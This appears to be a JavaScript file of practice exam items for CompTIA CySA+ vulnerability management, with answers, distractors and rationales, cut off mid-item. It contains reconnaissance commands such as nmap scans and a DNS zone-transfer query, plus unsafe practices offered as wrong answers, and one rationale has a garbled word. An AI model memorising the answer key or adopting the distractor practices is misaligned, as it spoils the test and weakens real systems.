#!/usr/bin/env node
'use strict';

// CompTIA CySA+ (CS0-003) Domain 2: Vulnerability Management — 90 Original Scenario Items
// Topics: CYSA2.1 (18), CYSA2.2 (18), CYSA2.3 (18), CYSA2.4 (18), CYSA2.5 (18) = 90 items.

const { computeCvss31Base } = require('./comptia_cysa_plus_blueprint.cjs');

const S3 = 'cysa-skill-vuln-scoring';
const S2 = 'cysa-skill-detection-hunting';

const CYSA_ITEMS_D2 = [
  // ================= CYSA2.1 (18 items) =================
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A vulnerability analyst scans 120 RHEL 9 application servers without SSH credentials and receives `640` High findings based on `OpenSSH 8.7p1` and `Apache 2.4.53` banners, even though sysadmins patched all servers yesterday via `dnf update --security`. Why did this happen, and how is scan accuracy fixed?',
    answer: 'Enterprise Linux backports CVE fixes into stable version numbers; switch to SSH credentialed scans.',
    distractors: [
      '`dnf update` deletes `/etc/ssh/sshd_config` banners; reboot into Windows PE to rescan.',
      'Unauthenticated TCP scans cannot reach port 22 or 443; open Telnet port 23.',
      'RHEL 9 disables TCP three-way handshakes; switch Nmap to `-sP` ping-only.',
    ],
    rationale: 'Red Hat, Ubuntu, and SUSE backport security patches into frozen major/minor package versions so ABI compatibility stays intact; unauthenticated banner checks see `8.7p1` and flag false positives, whereas **credentialed SSH scans** query the local `rpm`/`dpkg` database for exact patch levels.',
    wrongReasons: [
      '`dnf` updates binary packages cleanly without deleting SSH configs, and RHEL hosts do not run Windows PE.',
      'the scanner clearly reached ports 22 and 443 to read those service banners; opening Telnet adds cleartext risk.',
      'ping-only discovery (`-sn`) checks host liveness without evaluating any software vulnerabilities.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'evaluate',
    prompt: 'A municipal water utility asks the security team to assess firmware vulnerabilities across `42` legacy SCADA Modbus/TCP PLCs (`TCP 502`) controlling chlorine dosing pumps. Active Nmap service probing previously caused two PLCs to fault. Which discovery method is safest?',
    answer: 'Passive SPAN/TAP traffic analysis paired with offline config exports and vendor CVE advisories.',
    distractors: [
      'Active vulnerability scan using `"Safe Checks = Disabled"` at `02:00` local time.',
      'UDP flood port scanning (`nmap -sU -T5 --min-rate 10000`) across the OT VLAN.',
      'Automated Metasploit exploit verification against live `TCP 502` coils.',
    ],
    rationale: 'Safety-critical ICS/SCADA PLCs have deterministic real-time microcontrollers with fragile TCP/IP stacks that crash on malformed or rapid packets; **passive network monitoring** over a SPAN/TAP port + offline configuration/firmware inventory achieves zero-packet discovery.',
    wrongReasons: [
      'disabling `"Safe Checks"` runs denial-of-service and memory-corruption plugins that can halt live chlorine dosing.',
      '`-T5` insane-rate UDP scanning saturates embedded PLC NIC buffers and triggers watchdog faults.',
      'active exploit modules can flip physical Modbus coil states on live water-treatment valves.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Remote field engineers connect laptops only sporadically via split-tunnel VPN and are almost never online during the company\'s Sunday `01:00–04:00` network vulnerability scan window. Which architecture closes this visibility gap?',
    answer: 'Deploy lightweight host-based vulnerability agents reporting asynchronously to a cloud console.',
    distractors: [
      'Force all remote engineers to mail physical laptops to headquarters every Friday.',
      'Expose SMB port 445 on home routers so headquarters can scan public residential IPs.',
      'Expand the Sunday network scan window from three hours to four hours.',
    ],
    rationale: 'Host-based vulnerability agents inspect local packages, registry keys, and third-party apps continuously whenever the laptop powers on—uploading encrypted deltas over HTTPS without requiring VPN presence during fixed scan windows.',
    wrongReasons: [
      'weekly physical shipping of field laptops halts engineering productivity and is operationally absurd.',
      'exposing SMB 445 to the public internet invites immediate ransomware exploitation.',
      'an extra Sunday hour at 04:00 still misses sleeping laptops that are powered off all weekend.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An analyst runs `nmap -sS -sV -O -p 1-1024 -T2 10.50.4.0/26` during an authorized internal assessment. How many IPv4 addresses are in `/26` (`usable hosts` excluding network/broadcast), and what does `-sS` with `-T2` accomplish?',
    answer: '64 total addresses (`62` usable hosts); TCP SYN half-open scan using polite reduced-bandwidth timing.',
    distractors: [
      '128 total addresses (`126` usable hosts); UDP full-connect scan at insane speed.',
      '32 total addresses (`30` usable hosts); Xmas FIN/PSH/URG stealth scan.',
      '64 total addresses (`62` usable hosts); aggressive SCTP cookie-echo exploit.',
    ],
    rationale: '`/26` spans `2^(32 - 26) = 64` IPv4 addresses (`62` standard usable hosts), `-sS` performs a TCP SYN scan (sending `RST` upon `SYN/ACK` without completing a full handshake), `-sV -O` fingerprints service versions and OS, and `-T2` (`Polite`) throttles probe rate to protect fragile links.',
    wrongReasons: [
      '`128` addresses corresponds to `/25`, UDP scanning uses `-sU`, and insane speed is `-T5`.',
      '`32` addresses corresponds to `/27`, and TCP Xmas scanning uses `-sX`.',
      'SCTP cookie-echo scanning uses `-sY` rather than `-sS`.',
    ],
    verify: () => 2 ** (32 - 26) === 64 && (2 ** (32 - 26)) - 2 === 62,
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'When configuring an external perimeter vulnerability scan from a cloud scanner IP to measure what an unauthenticated internet attacker sees, which firewall accommodation is appropriate—and which is a flawed practice?',
    answer: 'Bypass IPS rate-limiting/shunning for the scanner IP so ports aren\'t hidden, but NEVER open internal ports closed to the internet.',
    distractors: [
      'Add an `ANY-ANY PERMIT` firewall rule for the scanner IP bypassing all DMZ ACLs.',
      'Provide Domain Admin credentials to the external perimeter scan so it logs into Active Directory.',
      'Block the external scanner IP at the ISP router so zero findings are reported.',
    ],
    rationale: 'Allowlisting the scanner against dynamic IPS auto-shunning ensures port-scan rate limits don\'t blind the test mid-run, while keeping actual firewall port ACLs untouched preserves realistic external attack-surface measurement.',
    wrongReasons: [
      'an `ANY-ANY` firewall bypass exposes internal-only ports to the external scan, distorting perimeter attack-surface truth.',
      'external attack-surface scans specifically validate *unauthenticated* internet exposure rather than internal AD logins.',
      'blocking the authorized scanner produces a 100% false-negative report.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'What principle of least privilege should govern the service account used by Nessus/Qualys for **credentialed Windows vulnerability scans**?',
    answer: 'Use a dedicated read-only local/scan audit account restricted from interactive RDP and rotated regularly.',
    distractors: [
      'Share the interactive Enterprise Admin account password across all scanners and devs.',
      'Disable password authentication so anonymous Null Sessions can read the registry.',
      'Grant the scan account `dsReplicationGetChangesAll` on every Domain Controller.',
    ],
    rationale: 'Because a vulnerability scanner touches every server in the enterprise, compromising an over-privileged Enterprise Admin scan credential hands an attacker the entire forest; scoping dedicated scan accounts to least-privilege audit access, denying interactive Logon Type 2/10, and vaulting/rotating credentials limits blast radius.',
    wrongReasons: [
      'shared Enterprise Admin credentials turn the scanner console into a single-point-of-compromise crown jewel.',
      'enabling anonymous Null Sessions exposes registry and SAM enumeration to any unauthenticated rogue host.',
      'replication secret rights (`DCSync`) are never needed for patch-level registry/WMI checks.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'Auto-scaling AWS EC2 worker nodes launch for 22 minutes during afternoon traffic bursts and terminate before the midnight network scanner runs. Which combination provides continuous vulnerability visibility without slowing instance boot?',
    answer: 'Scan golden AMIs/container images in CI/CD plus event-driven AWS Inspector agentless/SSM assessment on launch.',
    distractors: [
      'Keep terminated instances running idle 24/7 solely to catch the midnight network scan.',
      'Exempt all auto-scaling compute fleets from vulnerability management policies.',
      'Run unauthenticated Nmap SYN scans from the public internet every thirty seconds.',
    ],
    rationale: 'Ephemeral cloud fleets require shifting assessment left onto golden AMIs/containers pre-deploy AND triggering event-driven/SSM inventory assessment (`Amazon Inspector`) immediately upon EC2 launch—without paying 24/7 compute waste.',
    wrongReasons: [
      'leaving burst instances running 24/7 defeats cloud elasticity and wastes massive compute spend.',
      'exempting production customer-facing workers creates an unmonitored vulnerable tier.',
      'external Nmap SYN scans cannot inspect internal private-subnet package versions or OS CVEs.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'During Nmap TCP port enumeration, port `80` returns `SYN/ACK`, port `22` returns `RST`, and port `3389` returns **no response** (or `ICMP Type 3 Code 13 Administratively Prohibited`). How does Nmap classify ports `80`, `22`, and `3389` respectively?',
    answer: '`80` = `open`, `22` = `closed`, `3389` = `filtered`.',
    distractors: [
      '`80` = `filtered`, `22` = `open`, `3389` = `closed`.',
      '`80` = `open`, `22` = `filtered`, `3389` = `open|filtered`.',
      '`80` = `closed`, `22` = `closed`, `3389` = `open`.',
    ],
    rationale: '`SYN/ACK` proves an application socket is actively listening (`open`); `RST` proves packets reached the host OS stack with nothing listening (`closed`); silent packet drop or ICMP prohibited proves a stateful firewall/ACL blocked the probe (`filtered`).',
    wrongReasons: [
      '`SYN/ACK` never indicates `filtered`, and `RST` indicates `closed` rather than `open`.',
      '`RST` is definitive proof of an unfiltered `closed` port rather than `filtered`.',
      '`SYN/ACK` on port 80 is `open`, and dropped probes on 3389 are `filtered`, not `open`.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Why is UDP vulnerability and port scanning (`nmap -sU`) substantially slower and more prone to `open|filtered` ambiguity than TCP SYN scanning?',
    answer: 'Open UDP ports often stay silent on generic probes, and Linux kernels rate-limit ICMP Port Unreachable (`1/sec`).',
    distractors: [
      'UDP requires a seven-way cryptographic Diffie-Hellman handshake per port.',
      'IPv4 routers drop all UDP datagrams with destination ports above `1024`.',
      'Ethernet switches serialize UDP frames at 10 Mbps half-duplex.',
    ],
    rationale: 'Connectionless UDP has no `SYN/ACK`: an open UDP service usually ignores empty/malformed probes (indistinguishable from a firewall drop -> `open|filtered`), and RFC 1812 / Linux rate-limits `ICMP Type 3 Code 3` (`closed`) responses to ~1 per second, stretching full 65,535-port UDP scans to hours without protocol-specific payloads (`-sV`).',
    wrongReasons: [
      'UDP is stateless/connectionless with zero transport-layer handshake.',
      'routers forward high-port UDP (`DNS responses`, `QUIC 443`, `WireGuard 51820`) normally unless ACL-blocked.',
      'switches forward Ethernet frames identically regardless of Layer 4 TCP vs UDP protocol.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An organization maintains `1,600` known servers in its CMDB, yet an ARP/ICMP/passive-DNS asset discovery sweep across all internal RFC 1918 subnets identifies `2,000` active IP endpoints. What is the organization\'s CMDB asset visibility coverage, and why are the `400` untracked hosts high risk?',
    answer: '80.0% CMDB coverage; the 400 shadow-IT/rogue hosts miss routine credentialed scans and EDR agents.',
    distractors: [
      '125.0% CMDB coverage; untracked hosts automatically inherit CIS Level 2 hardening.',
      '96.0% CMDB coverage; rogue IoT devices cannot bridge VLANs or run services.',
      '20.0% CMDB coverage; CMDB records prevent physical switch ports from passing traffic.',
    ],
    rationale: '`1,600 / 2,000 = 80.0%` managed visibility, leaving `20.0%` (`400` hosts—such as rogue Raspberry Pis, lab VMs, or forgotten appliances) unpatched, unmonitored by EDR, and prime pivot footholds unless NAC (`802.1X`) and continuous discovery are enforced.',
    wrongReasons: [
      '`1600 / 2000` is `80.0%`, and unmanaged shadow-IT builds start with default unhardened configs.',
      '`400` missing hosts out of `2,000` is a `20%` gap (not `4%`), and unpatched appliances routinely serve as pivot points.',
      '`20.0%` is the *unmanaged gap* (`400/2000`), and passive CMDB databases do not block Layer 2 ports without 802.1X NAC.',
    ],
    verify: () => (1600 / 2000) * 100 === 80 && 2000 - 1600 === 400,
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Which OpenVAS / Nessus scan setting ensures the scanner evaluates CVE applicability using non-destructive version/banner/local checks WITHOUT executing crash-prone buffer-overflow or DoS payloads against production web servers?',
    answer: 'Enable **Safe Checks** (`safe_checks = yes`).',
    distractors: [
      'Enable **Paranoid CGI Polymorphic Fuzzing** (`thorough_tests = max_dos`).',
      'Disable host ping checks and set concurrent checks per host to `500`.',
      'Turn off credentialed SSH/SMB authentication across production.',
    ],
    rationale: 'Enabling **Safe Checks** disables destructive/denial-of-service plugins that probe vulnerabilities by crashing daemons or exhausting memory, relying instead on safe protocol handshakes and authenticated package checks.',
    wrongReasons: [
      'destructive DoS/fuzzing plugins intentionally stress memory boundaries and can bring down live production services.',
      '500 simultaneous plugin threads against a single host can overwhelm connection pools and cause a self-inflicted outage.',
      'disabling credentials reduces accuracy without protecting fragile services from active DoS plugins.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A cloud team wants to audit `85` AWS accounts daily for unencrypted EBS volumes, public RDS snapshots, overly permissive Security Groups (`0.0.0.0/0` on `22/3389`), and missing IAM MFA. Which specialized assessment category addresses cloud control-plane misconfigurations?',
    answer: 'Cloud Security Posture Management (`CSPM` — e.g., AWS Security Hub / Config / Prowler).',
    distractors: [
      'Static Application Security Testing (`SAST`) on mobile Swift code.',
      'External unauthenticated ICMP ping sweeps of CloudFront edge IPs.',
      'Offline memory forensics (`Volatility`) on developer MacBooks.',
    ],
    rationale: '**CSPM** continuously queries cloud provider control-plane APIs (`AWS Config`, `Security Hub`, `IAM`, `EC2`, `RDS`, `S3`) against CIS AWS Foundations / NIST benchmarks to catch misconfigurations that network port scanners never see.',
    wrongReasons: [
      'SAST inspects application source code rather than live cloud IAM MFA or RDS snapshot sharing flags.',
      'pinging CDN Anycast IPs reveals nothing about private EBS encryption or IAM policies across 85 accounts.',
      'endpoint RAM dumps do not audit multi-account cloud control-plane configurations.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'In SCAP (Security Content Automation Protocol), what is the distinct role of **XCCDF** versus **CPE** during automated configuration compliance scanning?',
    answer: 'XCCDF defines structured benchmark checklists/rules; CPE provides standardized vendor-product-version naming.',
    distractors: [
      'XCCDF encrypts network packets; CPE assigns dynamic IPv6 host addresses.',
      'XCCDF exploits SQL injection bugs; CPE cracks Kerberos service tickets.',
      'XCCDF transports STIX threat feeds; CPE formats firewall syslog headers.',
    ],
    rationale: 'Within NIST\'s SCAP suite, **XCCDF** (Extensible Configuration Checklist Description Format) expresses hardening benchmarks/profiles, **OVAL** encodes machine-testable system state checks, **CPE** (Common Platform Enumeration, e.g., `cpe:2.3:o:redhat:enterprise_linux:9`) names platforms, and **CVE/CVSS** identify and score flaws.',
    wrongReasons: [
      'IPsec/TLS encrypt packets and DHCPv6/SLAAC assign IPv6 addresses, not SCAP XML specifications.',
      'SCAP is strictly a defensive compliance/vulnerability standard, not an exploitation or cracking toolkit.',
      'TAXII transports STIX feeds and RFC 5424 formats syslog headers.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An internal vulnerability scanner sits in Management VLAN `10` (`10.10.0.5`) and scans Database VLAN `40` (`10.40.0.0/24`) through an internal stateful firewall. Every host in VLAN `40` suddenly shows `0` open ports and `12` seconds scan timeout per port, while CPU on the internal firewall spikes to `98%`. What caused this degradation?',
    answer: 'Scanner SYN volume exhausted the stateful firewall\'s connection-tracking state table; deploy distributed local scan engines.',
    distractors: [
      'Database servers in VLAN `40` uninstalled their TCP/IP network stacks.',
      'VLAN ID `40` is reserved by IEEE 802.1Q for broadcast-only multicast video.',
      'SHA-256 certificate hashing on `10.10.0.5` corrupted Ethernet CRC trailers.',
    ],
    rationale: 'Scanning thousands of ports across hundreds of hosts through a central stateful firewall creates ratusan of thousands of half-open session-table entries—exhausting firewall state memory and dropping probes! Placing **distributed local scan sensors** inside major network zones (reporting back over one TLS port) eliminates cross-firewall state exhaustion.',
    wrongReasons: [
      'production databases remain online for local app servers; the bottleneck is clearly the `98%` CPU stateful firewall.',
      'VLAN `40` is a standard usable IEEE 802.1Q VLAN ID (`1–4094`).',
      'application-layer TLS hashing never alters NIC Layer 2 Ethernet FCS/CRC calculation.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Which wireless security assessment technique passively captures `802.11` management beacons and probe requests via a monitor-mode adapter (`airodump-ng` / WIPS sensors) to locate **rogue Wi-Fi access points** plugged into corporate wall jacks?',
    answer: 'Passive RF wireless site survey / WIPS BSSID-to-wired-MAC correlation.',
    distractors: [
      'Credentialed WMI registry scanning of cloud Linux virtual machines.',
      'Static SAST source-code scanning of internal Python scripts.',
      'External WHOIS registrar lookups against corporate domain names.',
    ],
    rationale: 'Wireless Intrusion Prevention System (WIPS) sensors or monitor-mode RF surveys capture `802.11` SSIDs, BSSIDs, encryption (`Open/WEP/WPA2-PSK` vs enterprise `802.1X`), and signal strength—correlating adjacent MAC addresses on switch CAM tables to shut down rogue AP switch ports.',
    wrongReasons: [
      'cloud Linux VMs have no local office `802.11` RF radios to detect physical rogue APs.',
      'SAST inspects source code files and cannot sense rogue radio-frequency access points.',
      'WHOIS queries public domain registration records rather than physical Layer 1/2 Wi-Fi beacons.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An external attack-surface management (EASM) tool runs `dig @ns1.company.com company.com AXFR` and receives all `1,420` internal and external DNS host records in one response! Which DNS misconfiguration allowed this enumeration, and how is it fixed?',
    answer: 'Unrestricted DNS Zone Transfers (`AXFR`); restrict `allow-transfer` strictly to authorized secondary name servers + TSIG.',
    distractors: [
      'DNSSEC NSEC5 signing; disable UDP port 53 across all public resolvers.',
      'Short 300-second A-record TTLs; raise all TTLs to 604,800 seconds.',
      'Missing SPF `-all` mechanism; delete all MX records from the zone.',
    ],
    rationale: 'Allowing `AXFR` (`TCP 53` full zone transfer) to arbitrary internet IPs hands attackers a complete blueprint of hostnames, IPs, and naming conventions in seconds; restricting `allow-transfer` to secondary DNS IPs authenticated with cryptographic **TSIG** keys closes the leak.',
    wrongReasons: [
      'blocking UDP 53 on public authoritative name servers takes the entire corporate domain offline.',
      'DNS record caching TTL values have zero impact on whether `AXFR` zone transfers are permitted.',
      'SPF and MX govern email delivery and have nothing to do with `AXFR` zone transfer permissions.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A bank\'s quarterly vulnerability scan runs at `12:00` every first Monday, while PCI DSS 4.0 and threat-informed defense require continuous assurance after material network changes and high-EPSS KEV disclosures. What shift upgrades compliance-driven point-in-time scanning into mature continuous vulnerability management?',
    answer: 'Combine continuous endpoint agents, CI/CD image gates, EASM perimeter monitoring, and KEV-triggered targeted rescans.',
    distractors: [
      'Switch from quarterly scans to once-annual external port scans only.',
      'Run unauthenticated ICMP ping sweeps every minute and stop credentialed scans.',
      'Delegate vulnerability scanning exclusively to external auditors once per year.',
    ],
    rationale: 'Attackers weaponize newly disclosed CVEs within hours—meaning 90-day quarterly scan gaps leave long exposure windows; combining continuous agents, pre-deploy CI/CD gates, change-triggered scans, and rapid CISA KEV lookups shrinks exposure from months to hours.',
    wrongReasons: [
      'annual-only scanning fails both PCI DSS quarterly/post-change mandates and basic cyber hygiene.',
      'ICMP ping sweeps check liveness without detecting a single missing patch or CVE.',
      'waiting a full year for external auditors leaves internal and external vulnerabilities unmanaged for 364 days.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.1', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'When an analyst queries `Shodan` or `Censys` for the company\'s `/22` public IPv4 allocation (`4 * 256 = 1,024` public IPs), what type of reconnaissance is being performed from the company\'s perspective?',
    answer: 'Passive external OSINT footprinting (querying third-party internet-wide scan indices without sending packets to company hosts).',
    distractors: [
      'Active authenticated SMB vulnerability scanning across internal VLANs.',
      'Intrusive grey-box penetration exploitation of Active Directory.',
      'Source-code Static Application Security Testing (`SAST`).',
    ],
    rationale: 'Querying `Shodan` or `Censys` searches pre-indexed banners already collected by third-party crawlers—sending zero new packets from the analyst to target infrastructure while revealing exposed RDP, VNC, industrial ports, or expired TLS certs across all `1,024` `/22` IPs.',
    wrongReasons: [
      'searching Shodan sends HTTPS queries to `shodan.io`, not authenticated SMB probes to internal VLANs.',
      'passive OSINT search engines do not exploit Active Directory.',
      'SAST analyzes application source repositories rather than internet-indexed IPv4 banners.',
    ],
    verify: () => 2 ** (32 - 22) === 1024,
  },

  // ================= CYSA2.2 (18 items) =================
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A DAST scanner reports `Critical: SQL Injection on /products?id=12` because the server returned an HTTP `500` page when sent a single quote, yet code inspection confirms `/products` uses strict integer parsing and returned a generic validation stack page with zero database interaction. How is this finding classified?',
    answer: 'False positive (scanner misinterpreted a generic 500 error as SQL syntax execution).',
    distractors: [
      'False negative (scanner missed an active remote-code-execution backdoor).',
      'True positive requiring immediate emergency database rebuild from tape.',
      'Zero-day kernel privilege escalation inside the host hypervisor.',
    ],
    rationale: 'A **false positive** occurs when a scanner flags a vulnerability that does not actually exist—here, heuristic DAST error-page matching mistook an unhandled integer-cast `500` status for a SQL parser failure (though hiding verbose `500` errors is still good hygiene).',
    wrongReasons: [
      'a false negative is an *unreported real vulnerability*, the exact opposite of a non-existent flagged flaw.',
      'when verified source review and controlled testing prove zero SQL query concatenation exists, it is not a true positive SQLi.',
      'an application HTTP `500` integer parse exception is unrelated to hypervisor kernel privilege escalation.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An external vulnerability scan against `app.company.com` reports `0` web vulnerabilities, yet a penetration tester manually discovers a critical Stored XSS flaw two days later because the automated scanner\'s IP was silently blocked after 10 requests by CloudFront WAF rate-limiting! What happened to the automated scan?',
    answer: 'WAF rate-limiting induced widespread **false negatives** by blocking the scanner mid-assessment.',
    distractors: [
      'The scanner produced 100% false positives due to RHEL package backporting.',
      'Stored XSS can only be detected via offline physical hard-drive imaging.',
      'TLS 1.3 automatically patches Stored XSS inside JavaScript frameworks.',
    ],
    rationale: 'When an upstream WAF or rate-limiter drops/403s the DAST scanner\'s probes after a handful of requests, the scanner never exercises application endpoints and outputs a deceptively clean report full of **false negatives**!',
    wrongReasons: [
      'reporting zero vulnerabilities when real Stored XSS exists is a false *negative*, not a false positive.',
      'authenticated DAST, IAST, and SAST all detect Stored XSS without physical disk imaging.',
      'TLS encrypts transport in flight and never sanitizes unsafely rendered DOM/HTML payloads.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Match each DevSecOps testing tool class (`SAST`, `DAST`, `SCA`) to what it analyzes in a modern CI/CD pipeline.',
    answer: 'SAST = proprietary source/bytecode; DAST = running HTTP app; SCA = open-source dependencies/SBOM.',
    distractors: [
      'SAST = live HTTP endpoints; DAST = `package-lock.json`; SCA = Wi-Fi radio beacons.',
      'SAST = open-source licenses only; DAST = static C++ headers; SCA = firewall ACLs.',
      'SAST = physical badge logs; DAST = Active Directory GPOs; SCA = RAM dumps.',
    ],
    rationale: '**SAST** statically analyzes first-party source code/ASTs pre-build; **DAST** sends black-box HTTP payloads against a running staging deployment; **SCA** inventories third-party open-source packages (`npm`, `Maven`, `PyPI`) and SBOMs against CVE advisories.',
    wrongReasons: [
      'this swaps SAST with DAST and misassigns SCA to wireless RF scanning.',
      'open-source license/CVE checks belong to SCA, and static C++ header inspection belongs to SAST.',
      'none of SAST, DAST, or SCA audit physical doors, AD GPOs, or forensic RAM images.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Which application testing approach deploys lightweight instrumentation agents *inside* the running JVM/.NET/Node runtime during automated QA functional tests—combining runtime HTTP request context with exact line-of-code call stacks to cut SAST false positives?',
    answer: 'Interactive Application Security Testing (`IAST`).',
    distractors: [
      'Unauthenticated external TCP SYN port sweeping.',
      'Passive DNS zone-transfer (`AXFR`) enumeration.',
      'Offline SCAP/XCCDF BIOS compliance auditing.',
    ],
    rationale: '**IAST** instruments the running application server from within during QA/API test execution, observing real data flows from HTTP sources into SQL/command sinks—yielding far fewer false positives than SAST while pinpointing exact code lines unlike black-box DAST.',
    wrongReasons: [
      'TCP SYN port sweeps check Layer 4 port openness without inspecting JVM/.NET call stacks.',
      'DNS `AXFR` enumerates domain records rather than runtime code execution paths.',
      'SCAP/XCCDF checks host OS/BIOS configurations rather than instrumented web dataflow sinks.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A container scanner (`Trivy` / `Grype`) flags `142` High/Critical OS package CVEs (`curl`, `gcc`, `apt`, `perl`) inside a Python microservice image built on `FROM ubuntu:20.04`, even though the Python app uses none of those CLI tools. Which Dockerfile change eliminates >90% of this attack surface and scan noise?',
    answer: 'Use a multi-stage build into a minimal `distroless` / `chainguard` / `alpine` runtime image running as non-root.',
    distractors: [
      'Add `RUN chmod 777 /` and keep `ubuntu:20.04` with `--privileged`.',
      'Pass `--ignore-unfixed --severity UNKNOWN` so CI ignores Critical CVEs.',
      'Bundle an SSH server (`openssh-server`) inside every microservice container.',
    ],
    rationale: 'Full general-purpose OS base images (`ubuntu`, `debian`) ship hundreds of compilers, shells, and utilities attackers love (`LOLBins`) that inflate CVE counts; multi-stage builds copy only the compiled artifact/venv into a minimal **distroless** non-root image lacking `/bin/sh`, `curl`, and package managers.',
    wrongReasons: [
      'world-writable `/` plus `--privileged` grants trivial container-to-host root escape.',
      'silencing Critical scanner output leaves all 142 vulnerable binaries exploitable inside production pods.',
      'adding `sshd` to containers violates immutable single-process container hygiene and adds more CVEs.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Following Executive Order 14028 and enterprise supply-chain requirements, customers ask for a machine-readable inventory of every library, version, hash, and supplier compiled into a software release so zero-days like `Log4Shell` can be located in minutes. What artifact satisfies this?',
    answer: 'A Software Bill of Materials (`SBOM`) in `CycloneDX` or `SPDX` format.',
    distractors: [
      'A marketing SOC 2 Type I cover letter PDF with no package list.',
      'A Wireshark `.pcapng` trace of the corporate lobby guest Wi-Fi.',
      'An obfuscated Windows Registry `.reg` hive backup.',
    ],
    rationale: 'An **SBOM** serialized in **CycloneDX** or **SPDX** (JSON/XML) enumerates direct and transitive software components, versions, `purl`/CPE identifiers, and hashes—allowing security teams to query affected apps instantaneously when a new library CVE drops.',
    wrongReasons: [
      'a high-level audit attestation letter contains zero dependency package versions or transitive graphs.',
      'guest Wi-Fi packet captures have nothing to do with compiled software dependency trees.',
      'Registry exports do not catalog application open-source dependency trees.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A pre-commit / CI secret scanner (`Gitleaks` / `TruffleHog`) alerts that a developer accidentally pushed an AWS `AKIA...` access key to a feature branch, then ran `git rm .env && git commit -m "remove key"` on the next commit. Why is the key STILL compromised, and what is the mandatory first action?',
    answer: 'Git history retains prior commits/blobs; revoke and rotate the IAM access key in AWS immediately.',
    distractors: [
      '`git rm` cryptographically shreds prior commits; no AWS rotation is needed.',
      'Rename the Git branch from `feature/auth` to `main` to hide commit history.',
      'Wait thirty days for Git garbage collection to expire the AWS IAM key.',
    ],
    rationale: 'Deleting a file in a subsequent Git commit leaves the secret readable in `git log -p` commit history (and any cloned forks/CI caches); **revoking/deactivating and rotating the exposed credential immediately** in AWS IAM comes first, followed by CloudTrail audit and history purge (`git-filter-repo`).',
    wrongReasons: [
      '`git rm` only removes the file from the latest tree snapshot while preserving full cleartext history in `.git/objects`.',
      'merging or renaming into `main` broadcasts the leaked commit history to every developer and CI runner.',
      'referenced parent commits are *never* garbage-collected, and attackers scrape leaked keys within seconds.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Before deploying Terraform / CloudFormation templates to production, a DevSecOps pipeline runs `Checkov` / `tfsec` on pull requests to block `aws_s3_bucket` resources missing KMS encryption or `aws_security_group` rules opening `0.0.0.0/0` to port `22`. What category of scanning is this?',
    answer: 'Infrastructure-as-Code (`IaC`) static security scanning.',
    distractors: [
      'Dynamic black-box web fuzzing (`DAST`).',
      'Post-incident memory Volatility dump analysis.',
      'Active ICS Modbus coil enumeration.',
    ],
    rationale: '**IaC static scanning** (`Checkov`, `tfsec`, `cfn_nag`, `Terrascan`) evaluates declarative Terraform, CloudFormation, Kubernetes YAML, and Helm manifests in Git pull requests—preventing cloud misconfigurations *before* a single cloud resource is provisioned!',
    wrongReasons: [
      'DAST probes live HTTP web servers after deployment rather than static `.tf` HCL files in Git.',
